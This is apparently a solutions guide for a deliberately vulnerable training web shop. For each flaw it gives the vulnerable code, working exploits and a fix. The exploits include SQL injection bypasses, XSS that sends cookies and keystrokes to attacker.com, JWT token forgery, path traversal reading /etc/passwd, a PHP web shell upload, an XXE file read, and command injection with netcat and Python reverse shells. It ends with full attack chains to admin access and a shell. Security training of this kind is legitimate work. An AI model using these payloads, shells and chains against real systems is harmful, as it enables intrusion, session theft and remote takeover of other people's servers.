# VulnShop - Detailed Solutions and Exploitation Guide

⚠️ **Warning**: This document contains complete exploitation details. Use only in authorized testing environments.

## 🟢 Easy Vulnerabilities - Solutions

### 1. SQL Injection in Login Form

**Vulnerability**: Username and password directly concatenated into SQL query without parameterization.

**Location**: `routes/auth.js` line 13
```javascript
const query = `SELECT * FROM users WHERE username = '${username}' AND password = '${password}'`;
```

**Exploitation**:

**Method 1: Comment-based bypass**
```
Username: admin'--
Password: anything
```

**Method 2: Boolean-based bypass**
```
Username: ' OR '1'='1'--
Password: anything
```

**Method 3: Direct admin login**
```
Username: admin' OR '1'='1' LIMIT 1--
Password: anything
```

**Remediation**:
```javascript
const stmt = db.prepare('SELECT * FROM users WHERE username = ? AND password = ?');
const user = stmt.get(username, hashedPassword);
```

---

### 2. Stored XSS in Product Reviews

**Vulnerability**: User review comments rendered without sanitization.

**Location**: `views/shop/product-detail.ejs` line 70
```ejs
<p class="mb-0"><%- review.comment %></p>
```

**Exploitation**:

**Payload 1: Basic alert**
```html
<script>alert('XSS')</script>
```

**Payload 2: Cookie theft**
```html
<script>
fetch('http://attacker.com/steal?c='+document.cookie)
</script>
```

**Payload 3: Session hijacking**
```html
<script>
new Image().src='http://attacker.com/log?cookie='+document.cookie;
</script>
```

**Payload 4: Keylogger**
```html
<script>
document.onkeypress = function(e) {
  fetch('http://attacker.com/keys?k='+e.key);
}
</script>
```

**Remediation**:
```ejs
<p class="mb-0"><%= review.comment %></p>
```
Use `<%=` instead of `<%-` to HTML-encode output.

---

### 3. Plaintext Password Storage

**Vulnerability**: Passwords stored without hashing.

**Location**: `routes/auth.js` line 36
```javascript
stmt.run(username, email, password, userRole);
```

**Exploitation**:

**Step 1**: Access database file
```bash
sqlite3 vulnshop.db
```

**Step 2**: Extract all passwords
```sql
SELECT username, password, email, role FROM users;
```

**Result**: All user passwords visible in plaintext.

**Remediation**:
```javascript
const bcrypt = require('bcrypt');
const hashedPassword = await bcrypt.hash(password, 10);
stmt.run(username, email, hashedPassword, userRole);

// For login verification:
const match = await bcrypt.compare(password, user.password);
```

---

### 4. Weak JWT Secret

**Vulnerability**: Predictable JWT secret key.

**Location**: `.env` line 4
```
JWT_SECRET=weak-jwt-secret
```

**Exploitation**:

**Step 1**: Decode existing JWT
```javascript
// Use jwt.io or:
const jwt = require('jsonwebtoken');
const decoded = jwt.decode(token);
console.log(decoded); // {id: 2, username: 'john', role: 'user'}
```

**Step 2**: Create admin token
```javascript
const jwt = require('jsonwebtoken');
const adminToken = jwt.sign(
  {id: 999, username: 'hacker', role: 'admin'},
  'weak-jwt-secret',
  {expiresIn: '24h'}
);
console.log(adminToken);
```

**Step 3**: Use forged token
- Replace cookie 'token' value in browser
- Access admin panel at `/admin/dashboard`

**Remediation**:
```javascript
// Generate strong random secret
const crypto = require('crypto');
const secret = crypto.randomBytes(64).toString('hex');
// Store in .env: JWT_SECRET=<generated-random-secret>
```

---

### 5. Reflected XSS in Search

**Vulnerability**: Search query reflected without encoding.

**Location**: `views/shop/products.ejs` line 15

**Exploitation**:

**URL**: `http://localhost:3000/products?search=<script>alert('XSS')</script>`

**Advanced Payload**:
```
http://localhost:3000/products?search=<img src=x onerror="fetch('http://attacker.com?c='+document.cookie)">
```

**Remediation**: Use proper output encoding in EJS template.

---

## 🟡 Medium Vulnerabilities - Solutions

### 6. NoSQL Injection in Product Search

**Vulnerability**: MongoDB `$where` operator with user input.

**Location**: `routes/shop.js` line 27-29
```javascript
query.$where = `this.name.toLowerCase().includes('${search.toLowerCase()}')`;
```

**Exploitation**:

**Payload 1**: Always true condition
```
search: ') || true || ('
```

**Payload 2**: Extract data
```
search: ') || this.price < 9999 || ('
```

**Payload 3**: JavaScript execution
```
search: '); return true; //
```

**Remediation**:
```javascript
// Use regex instead of $where
query.name = { $regex: search, $options: 'i' };
```

---

### 7. IDOR in User Profile

**Vulnerability**: No authorization check on user_id parameter.

**Location**: `routes/user.js` line 12

**Exploitation**:

**Step 1**: Login as any user (e.g., user ID 2)

**Step 2**: Access other profiles
```
GET /user/profile?user_id=1
GET /user/profile?user_id=3
```

**Automated enumeration**:
```bash
for i in {1..10}; do
  curl -b "connect.sid=<your-session>" \
    "http://localhost:3000/user/profile?user_id=$i"
done
```

**Remediation**:
```javascript
const userId = req.session.user.id; // Use session, not query param
const query = `SELECT id, username, email, role FROM users WHERE id = ?`;
const user = db.prepare(query).get(userId);
```

---

### 8. IDOR in Order Details

**Vulnerability**: Orders accessible without ownership validation.

**Exploitation**:

**URL**: `http://localhost:3000/user/order/1`

Try all order IDs sequentially to view other users' orders.

**Remediation**:
```javascript
const query = `SELECT * FROM orders WHERE id = ? AND user_id = ?`;
const order = db.prepare(query).get(orderId, req.session.user.id);
```

---

### 9. Path Traversal in Invoice Download

**Vulnerability**: Unvalidated file parameter.

**Location**: `routes/user.js` line 64-70

**Exploitation**:

**Read /etc/passwd**:
```
GET /user/download-invoice/1?file=../../../../etc/passwd
```

**Read application source**:
```
GET /user/download-invoice/1?file=../../../../server.js
```

**Read database**:
```
GET /user/download-invoice/1?file=../../../../vulnshop.db
```

**Remediation**:
```javascript
const path = require('path');
const filename = path.basename(req.query.file); // Remove directory components
const filePath = path.join(__dirname, '..', 'invoices', filename);

// Verify file is within allowed directory
if (!filePath.startsWith(path.join(__dirname, '..', 'invoices'))) {
  return res.status(403).send('Access denied');
}
```

---

### 10. Unrestricted File Upload

**Vulnerability**: No file type validation.

**Exploitation**:

**Step 1**: Create PHP shell
```php
<?php system($_GET['cmd']); ?>
```

**Step 2**: Upload via avatar form
```bash
curl -X POST http://localhost:3000/user/profile/upload-avatar \
  -H "Cookie: connect.sid=<session>" \
  -F "avatar=@shell.php"
```

**Step 3**: Access uploaded file
```
http://localhost:3000/uploads/avatars/shell.php?cmd=whoami
```

**Remediation**:
```javascript
const allowedTypes = ['image/jpeg', 'image/png', 'image/gif'];
if (!allowedTypes.includes(avatar.mimetype)) {
  return res.status(400).send('Invalid file type');
}

// Also verify actual file content, not just MIME type
const fileType = require('file-type');
const type = await fileType.fromBuffer(avatar.data);
```

---

### 11-12. CSRF Vulnerabilities

**Vulnerability**: No CSRF tokens on forms.

**Exploitation**:

**Attack Page** (csrf-attack.html):
```html
<!DOCTYPE html>
<html>
<body>
<h1>You won a prize! Click to claim:</h1>
<form id="csrf" method="POST" action="http://localhost:3000/auth/reset-password">
  <input type="hidden" name="email" value="victim@example.com">
  <input type="hidden" name="new_password" value="hacked123">
</form>
<script>
  document.getElementById('csrf').submit();
</script>
</body>
</html>
```

**Remediation**:
```javascript
// Install csrf package
const csrf = require('csurf');
const csrfProtection = csrf({ cookie: true });

app.use(csrfProtection);

// In routes:
res.render('form', { csrfToken: req.csrfToken() });

// In forms:
<input type="hidden" name="_csrf" value="<%= csrfToken %>">
```

---

## 🔴 Hard Vulnerabilities - Solutions

### 15. Privilege Escalation via Mass Assignment

**Vulnerability**: Role parameter accepted during registration.

**Exploitation**:

**Using curl**:
```bash
curl -X POST http://localhost:3000/auth/register \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "username=hacker&email=hacker@test.com&password=test123&role=admin"
```

**Using Burp Suite**:
1. Intercept registration request
2. Add `&role=admin` to POST data
3. Forward request
4. Login with created credentials - you're admin!

**Remediation**:
```javascript
// Explicitly set role, ignore user input
const userRole = 'user'; // Always user for registration
stmt.run(username, email, password, userRole);

// Or whitelist allowed fields
const { username, email, password } = req.body;
// role is not extracted from req.body
```

---

### 16. Privilege Escalation via JWT

**Vulnerability**: Weak JWT allows token forgery + insufficient validation.

**Complete Exploitation**:

**Method 1: Forge Token**
```javascript
const jwt = require('jsonwebtoken');

// Forge admin token
const fakeToken = jwt.sign(
  { id: 1, username: 'attacker', role: 'admin' },
  'weak-jwt-secret', // From .env
  { expiresIn: '24h' }
);

console.log('Forged admin token:', fakeToken);
```

**Method 2: Modify Existing Token**
```javascript
// Decode your current token
const decoded = jwt.decode(currentToken);

// Modify role
decoded.role = 'admin';

// Re-sign with weak secret
const newToken = jwt.sign(decoded, 'weak-jwt-secret');
```

**Usage**:
1. Replace cookie 'token' with forged token
2. Access `/admin/dashboard`

**Remediation**:
```javascript
// 1. Use strong random secret
JWT_SECRET=<64-character-random-hex>

// 2. Validate against database
const user = db.prepare('SELECT role FROM users WHERE id = ?').get(decoded.id);
if (user.role !== 'admin') {
  return res.status(403).send('Forbidden');
}
```

---

### 17. SQL Injection in API

**Vulnerability**: Unsanitized user ID in SQL query.

**Exploitation**:

**Basic injection**:
```
GET /api/user/1 UNION SELECT 1,2,3,4,5
```

**Extract all users**:
```
GET /api/user/1 UNION SELECT id,username,password,role,email FROM users--
```

**Extract using sqlmap**:
```bash
sqlmap -u "http://localhost:3000/api/user/1" --dump
```

**Remediation**:
```javascript
const stmt = db.prepare('SELECT id, username, email, role FROM users WHERE id = ?');
const user = stmt.get(req.params.id);
```

---

### 18. Mass Assignment in User Update API

**Vulnerability**: All fields updated without validation.

**Exploitation**:

```bash
curl -X POST http://localhost:3000/api/user/update \
  -H "Content-Type: application/json" \
  -H "Cookie: connect.sid=<session>" \
  -d '{"id": 2, "username": "john", "role": "admin"}'
```

**Remediation**:
```javascript
// Whitelist allowed fields
const allowedFields = ['username', 'email'];
const updates = {};
allowedFields.forEach(field => {
  if (req.body[field]) updates[field] = req.body[field];
});

// Verify user can only update their own record
if (req.body.id !== req.session.user.id) {
  return res.status(403).json({success: false, error: 'Forbidden'});
}
```

---

### 19. Command Injection

**Vulnerability**: User input passed to exec() without sanitization.

**Exploitation**:

**Basic command execution**:
```
host: localhost; whoami
```

**Read files**:
```
host: localhost; cat /etc/passwd
```

**Reverse shell**:
```
host: localhost; nc attacker.com 4444 -e /bin/bash
```

**Python reverse shell**:
```
host: localhost; python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("attacker.com",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
```

**Remediation**:
```javascript
// Use allowlist validation
if (!/^[a-zA-Z0-9.-]+$/.test(host)) {
  return res.render('admin/system', { 
    title: 'System Tools', 
    output: 'Invalid host format' 
  });
}

// Or use a safe library
const ping = require('ping');
ping.promise.probe(host).then(result => {
  res.render('admin/system', { output: JSON.stringify(result) });
});
```

---

### 21. XXE Attack

**Vulnerability**: XML parser resolves external entities.

**Exploitation**:

**Read /etc/passwd**:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<products>
  <product>
    <name>&xxe;</name>
  </product>
</products>
```

**SSRF attack**:
```xml
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://internal-server/admin">
]>
```

**Using curl**:
```bash
curl -X POST http://localhost:3000/api/import-products \
  -H "Content-Type: application/json" \
  -d '{"xml": "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><products><product><name>&xxe;</name></product></products>"}'
```

**Remediation**:
```javascript
const parser = new xml2js.Parser({
  explicitArray: false,
  xmlns: false,
  // Disable external entity resolution
  parseString: function(xml, callback) {
    xml = xml.replace(/<!DOCTYPE[^>]*>/g, '');
    xml2js.parseString(xml, callback);
  }
});

// Or use a secure XML parser
```

---

## 🔗 Complete Attack Chains

### Chain 1: Zero to Admin

**Step 1**: SQL Injection to extract admin credentials
```
POST /auth/login
username: ' UNION SELECT 1, 'admin', 'admin123', 'admin' --
password: anything
```

**Step 2**: Login as admin
```
username: admin
password: admin123
```

**Step 3**: Access admin panel
```
GET /admin/dashboard
```

### Chain 2: User to Root via RCE

**Step 1**: Create account
```
POST /auth/register
username: attacker
email: attacker@test.com
password: test123
```

**Step 2**: Upload PHP shell
```
POST /user/profile/upload-avatar
avatar: shell.php containing <?php system($_GET['cmd']); ?>
```

**Step 3**: Find uploaded file location
```
GET /user/download-invoice/1?file=../../../../uploads/avatars/shell.php
```

**Step 4**: Execute commands
```
GET /uploads/avatars/shell.php?cmd=whoami
```

**Step 5**: Escalate via admin panel (if you have admin access)
```
POST /admin/system/ping
host: localhost; sudo -i
```

---

## Testing Checklist

- [ ] SQL injection in login
- [ ] SQL injection in API endpoints
- [ ] NoSQL injection in search
- [ ] XSS (stored and reflected)
- [ ] CSRF on all state-changing operations
- [ ] IDOR on profile and orders
- [ ] Path traversal in downloads and logs
- [ ] File upload bypass
- [ ] Command injection in admin tools
- [ ] XXE in XML import
- [ ] JWT manipulation
- [ ] Mass assignment vulnerabilities
- [ ] Session fixation
- [ ] Privilege escalation paths

---

**Remember**: Always get written authorization before testing any system, even in training environments!
